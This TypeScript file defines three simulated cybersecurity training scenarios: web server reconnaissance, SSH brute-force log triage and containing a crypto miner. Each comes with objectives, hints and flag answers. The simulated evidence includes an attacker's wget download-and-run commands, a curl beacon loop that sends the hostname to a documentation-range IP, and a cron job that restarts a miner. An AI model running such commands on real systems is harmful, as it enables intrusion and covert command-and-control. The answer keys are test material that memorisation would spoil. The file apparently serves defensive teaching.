import type { ScenarioSummary } from '@/modules/range';
import type { Machine } from './shell';

/** An objective of a practice scenario, with its answer (never stored in events). */
export interface PracticeObjective {
  id: string;
  title: string;
  points: number;
  hint?: string;
  /** Answer checked by the platform from a salted hash. */
  flag?: string;
  /** Effect of a command, checked by the range. */
  effect?: string;
}

export interface PracticeScenario extends ScenarioSummary {
  briefing: string;
  objectives: PracticeObjective[];
  machine: Machine;
}

// ---- 1. Web server recon ---------------------------------------------------------------

const WEB = '(?:http://)?(?:web01|10\\.10\\.0\\.5)';
const CURL = `curl(?: -[sik]+)*`;

const webRecon: PracticeScenario = {
  id: 'web-recon',
  title: 'Web server recon',
  summary: 'Map a small web server and find what its owners forgot to hide.',
  difficulty: 'easy',
  minutes: 30,
  tags: ['web', 'recon'],
  briefing: [
    'You are on an attack box in a lab network. The target is web01 (10.10.0.5).',
    'Scan it, browse it with curl and report what you find. Everything stays inside the lab.',
  ].join('\n'),
  objectives: [
    {
      id: 'db-port',
      title: 'Which TCP port is the database listening on?',
      points: 10,
      hint: 'Scan the target: nmap web01',
      flag: '5432',
    },
    {
      id: 'robots',
      title: 'Read the notes behind the path robots.txt hides',
      points: 20,
      hint: 'Web servers list the paths they want kept out of search engines in /robots.txt.',
      flag: 'FLAG{r0b0ts_are_not_a_lock}',
    },
    {
      id: 'password',
      title: 'Find the database password left in a backup',
      points: 20,
      hint: 'The backup folder holds more than notes. Look for a .sql file.',
      flag: 'Winter2024!',
    },
  ],
  machine: {
    hostname: 'attackbox',
    user: 'student',
    home: '/home/student',
    motd: 'Lab network 10.10.0.0/24. Target: web01 (10.10.0.5). Type help to start.',
    files: {
      '/home/student/README.txt': 'Target: web01 (10.10.0.5)\nTools: nmap, curl\n',
      '/etc/hosts': '127.0.0.1 localhost\n10.10.0.5 web01\n',
    },
    commands: [
      {
        match: `nmap(?: -\\S+)* (?:web01|10\\.10\\.0\\.5)`,
        output: `Starting Nmap 7.94 ( https://nmap.org )
Nmap scan report for web01 (10.10.0.5)
Host is up (0.0011s latency).
Not shown: 997 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
5432/tcp open  postgresql

Nmap done: 1 IP address (1 host up) scanned in 0.42 seconds`,
      },
      {
        match: `${CURL} ${WEB}/?(?:index\\.html)?`,
        output: `<!doctype html>
<html><head><title>Shopfront</title></head>
<body><h1>Shopfront</h1><p>Our new shop opens soon.</p></body></html>`,
      },
      {
        match: `${CURL} ${WEB}/robots\\.txt`,
        output: 'User-agent: *\nDisallow: /backup-2024/',
      },
      {
        match: `${CURL} ${WEB}/backup-2024/?`,
        output: `<html><head><title>Index of /backup-2024</title></head><body>
<h1>Index of /backup-2024</h1>
<a href="notes.txt">notes.txt</a>
<a href="shop.sql">shop.sql</a>
</body></html>`,
      },
      {
        match: `${CURL} ${WEB}/backup-2024/notes\\.txt`,
        output: `Go-live checklist
- remove this folder before launch (!!)
- rotate the database password
FLAG{r0b0ts_are_not_a_lock}`,
      },
      {
        match: `${CURL} ${WEB}/backup-2024/shop\\.sql`,
        output: `-- shop database dump
-- connection: postgres://shop:Winter2024!@web01:5432/shop
CREATE TABLE products (id serial primary key, name text, price numeric);
INSERT INTO products (name, price) VALUES ('Mug', 9.5), ('Sticker', 2);`,
      },
      {
        match: `${CURL} ${WEB}/\\S*`,
        output: '<html><body><h1>404 Not Found</h1></body></html>',
      },
      { match: 'curl.*', output: "curl: (6) Could not resolve host. Try 'curl web01/'" },
      { match: 'nmap.*', output: 'Usage: nmap [options] <target>. Try: nmap web01' },
      {
        match: 'ping(?: -c ?\\d+)? (?:web01|10\\.10\\.0\\.5)',
        output: '64 bytes from web01 (10.10.0.5): icmp_seq=1 ttl=64 time=0.42 ms',
      },
      {
        match: '(?:ssh|psql)\\b.*',
        output: 'Out of scope for this lab: report what you find instead.',
      },
    ],
  },
};

// ---- 2. SSH brute force triage --------------------------------------------------------

const ATTACKER = '203.0.113.45';

function authLog(): string {
  const out: string[] = [];
  let sec = 3 * 3600 + 12 * 60;
  const two = (n: number) => String(n).padStart(2, '0');
  const at = () => {
    sec += 7;
    return `Mar  4 ${two(Math.floor(sec / 3600))}:${two(Math.floor(sec / 60) % 60)}:${two(sec % 60)}`;
  };
  const line = (msg: string, pid: number) => out.push(`${at()} soc-target sshd[${pid}]: ${msg}`);
  line('Accepted publickey for deploy from 10.0.4.12 port 50122 ssh2', 2201);
  const users = ['admin', 'root', 'test', 'oracle', 'admin', 'ubuntu', 'root', 'backup'];
  for (let i = 0; i < 24; i++) {
    const user = users[i % users.length]!;
    const invalid = user === 'admin' || user === 'test' || user === 'oracle' || user === 'ubuntu';
    line(
      `Failed password for ${invalid ? 'invalid user ' : ''}${user} from ${ATTACKER} port ${40000 + i * 3} ssh2`,
      2300 + i,
    );
    if (i % 9 === 4)
      line(`Failed password for root from 198.51.100.7 port ${51000 + i} ssh2`, 2400 + i);
  }
  line(`Accepted password for backup from ${ATTACKER} port 40077 ssh2`, 2350);
  line('pam_unix(sshd:session): session opened for user backup(uid=1002) by (uid=0)', 2350);
  line('Accepted publickey for deploy from 10.0.4.12 port 50190 ssh2', 2360);
  return `${out.join('\n')}\n`;
}

const logTriage: PracticeScenario = {
  id: 'ssh-triage',
  title: 'SSH brute force triage',
  summary: 'An alert fired overnight. Read the logs, find the intruder and what they left.',
  difficulty: 'medium',
  minutes: 45,
  tags: ['blue team', 'logs', 'linux'],
  briefing: [
    'The SOC flagged many failed SSH logins on soc-target last night.',
    'You have a copy of its logs and home folders. Find who attacked, which account fell and',
    'what the attacker dropped.',
  ].join('\n'),
  objectives: [
    {
      id: 'attacker',
      title: 'Which IP address ran the brute force?',
      points: 10,
      hint: "Count failed logins per address: grep 'Failed password' /var/log/auth.log",
      flag: ATTACKER,
    },
    {
      id: 'account',
      title: 'Which account did the attacker log in to?',
      points: 15,
      hint: "Successful logins say 'Accepted'.",
      flag: 'backup',
    },
    {
      id: 'dropper',
      title: 'Find the flag in the script the attacker downloaded',
      points: 25,
      hint: 'Shells keep a history of commands in a hidden file in the home folder.',
      flag: 'FLAG{f0ll0w_the_b4sh_h1story}',
    },
  ],
  machine: {
    hostname: 'soc-ws',
    user: 'analyst',
    home: '/home/analyst',
    motd: 'Evidence from soc-target is mounted under /. Type help to start.',
    files: {
      '/home/analyst/ticket.txt':
        'INC-4471: many failed SSH logins on soc-target (03:12 UTC).\nEvidence: /var/log/auth.log, /home\n',
      '/var/log/auth.log': authLog(),
      '/home/deploy/.bash_history': 'git pull\nsystemctl restart shop\n',
      '/home/backup/.bash_history': [
        'id',
        'uname -a',
        `wget http://${ATTACKER}/u.sh -O /tmp/.cache/u.sh`,
        'chmod +x /tmp/.cache/u.sh',
        '/tmp/.cache/u.sh &',
        'history -c',
        '',
      ].join('\n'),
      '/tmp/.cache/u.sh': [
        '#!/bin/sh',
        '# FLAG{f0ll0w_the_b4sh_h1story}',
        `while true; do curl -s http://${ATTACKER}/beacon?h=$(hostname); sleep 300; done`,
        '',
      ].join('\n'),
    },
    commands: [
      {
        match: 'awk.*',
        output:
          "awk is not available here. Try: grep 'Failed password' /var/log/auth.log | grep -c 203.0.113.45",
      },
    ],
  },
};

// ---- 3. Contain a crypto miner --------------------------------------------------------

const POOL = '198.51.100.23';

const PS = (miner: boolean) => `USER       PID %CPU %MEM COMMAND
root         1  0.0  0.1 /sbin/init
root       412  0.0  0.2 /usr/sbin/sshd -D
www-data   980  1.2  3.4 node /srv/app/server.js
${miner ? `root      4242 98.7  1.1 /usr/local/bin/.sysupdate --pool ${POOL}:3333 --threads 4\n` : ''}root      5120  0.0  0.1 ps aux`;

const SS = (miner: boolean) => `State  Local Address:Port   Peer Address:Port  Process
ESTAB  10.20.0.8:22         10.20.0.2:51544    users:(("sshd",pid=412))
ESTAB  10.20.0.8:443        10.20.0.9:40120    users:(("node",pid=980))
${miner ? `ESTAB  10.20.0.8:49822      ${POOL}:3333  users:((".sysupdate",pid=4242))` : ''}`;

const IPTABLES = (blocked: boolean) => `Chain INPUT (policy ACCEPT)
Chain FORWARD (policy ACCEPT)
Chain OUTPUT (policy ACCEPT)
${blocked ? `DROP       all  --  0.0.0.0/0    ${POOL}` : ''}`;

const containMiner: PracticeScenario = {
  id: 'contain-miner',
  title: 'Contain a crypto miner',
  summary:
    'A production server runs at full CPU. Stop the miner, cut it off and find how it returns.',
  difficulty: 'medium',
  minutes: 30,
  tags: ['incident response', 'linux'],
  briefing: [
    'prod-app-02 has been at 100% CPU since this morning and the team suspects a miner.',
    'You have a root shell. Contain it without taking the shop down, then find its persistence.',
  ].join('\n'),
  objectives: [
    {
      id: 'kill',
      title: 'Stop the mining process',
      points: 15,
      hint: 'List processes with ps aux and look at the CPU column, then kill <PID>.',
      effect: 'killed:4242',
    },
    {
      id: 'block',
      title: 'Block traffic to the mining pool',
      points: 15,
      hint: `Find the remote address with ss -tp, then: iptables -A OUTPUT -d <address> -j DROP`,
      effect: `blocked:${POOL}`,
    },
    {
      id: 'persistence',
      title: 'Find the flag in the job that restarts the miner',
      points: 20,
      hint: 'Scheduled jobs live in /etc/cron.d.',
      flag: 'FLAG{cr0n_brings_1t_back}',
    },
  ],
  machine: {
    hostname: 'prod-app-02',
    user: 'root',
    home: '/root',
    motd: 'prod-app-02: load average 4.02, 3.98, 3.91. Type help to start.',
    files: {
      '/root/NOTES.txt': 'Shop runs as www-data (node, pid 980). Do not stop it.\n',
      '/etc/cron.d/sysupdate': `# system update helper\n*/5 * * * * root /usr/local/bin/.sysupdate --pool ${POOL}:3333 # FLAG{cr0n_brings_1t_back}\n`,
      '/etc/cron.d/logrotate': '0 3 * * * root /usr/sbin/logrotate /etc/logrotate.conf\n',
      '/usr/local/bin/.sysupdate': '\u007fELF (binary)\n',
      '/var/log/syslog': `Mar  6 08:00:01 prod-app-02 CRON[4240]: (root) CMD (/usr/local/bin/.sysupdate --pool ${POOL}:3333)\nMar  6 08:00:02 prod-app-02 kernel: [ 9120.1] .sysupdate[4242]: high CPU usage\n`,
    },
    commands: [
      {
        match: '(?:ps(?: aux| -ef)?|top(?: -b)?(?: -n ?1)?)',
        output: PS(true),
        unless: 'killed:4242',
      },
      { match: '(?:ps(?: aux| -ef)?|top(?: -b)?(?: -n ?1)?)', output: PS(false) },
      {
        match: 'kill(?: -(?:9|KILL|15|TERM))? 4242',
        output: '',
        effect: 'killed:4242',
        unless: 'killed:4242',
      },
      {
        match: 'kill(?: -(?:9|KILL|15|TERM))? 980',
        output: 'Refused: that is the shop. Stopping it would cause an outage.',
      },
      { match: 'kill(?: -\\w+)? (\\d+)', output: 'kill: no such process' },
      { match: '(?:ss|netstat)(?: -\\w+)*', output: SS(true), unless: 'killed:4242' },
      { match: '(?:ss|netstat)(?: -\\w+)*', output: SS(false) },
      {
        match: `iptables -[AI] (?:OUTPUT -d|INPUT -s) ${POOL.replace(/\./g, '\\.')}(?:/32)? -j (?:DROP|REJECT)`,
        output: '',
        effect: `blocked:${POOL}`,
      },
      { match: 'iptables -L(?: -n)?(?: -v)?', output: IPTABLES(true), requires: `blocked:${POOL}` },
      { match: 'iptables -L(?: -n)?(?: -v)?', output: IPTABLES(false) },
      {
        match: 'iptables.*',
        output: 'iptables: Bad rule. Example: iptables -A OUTPUT -d <address> -j DROP',
      },
      {
        match: 'rm .*',
        output: 'Keep the evidence: the incident team will clean up after you report.',
      },
      { match: 'crontab -l', output: 'no crontab for root (system jobs are in /etc/cron.d)' },
    ],
  },
};

export const PRACTICE_SCENARIOS: PracticeScenario[] = [webRecon, logTriage, containMiner];
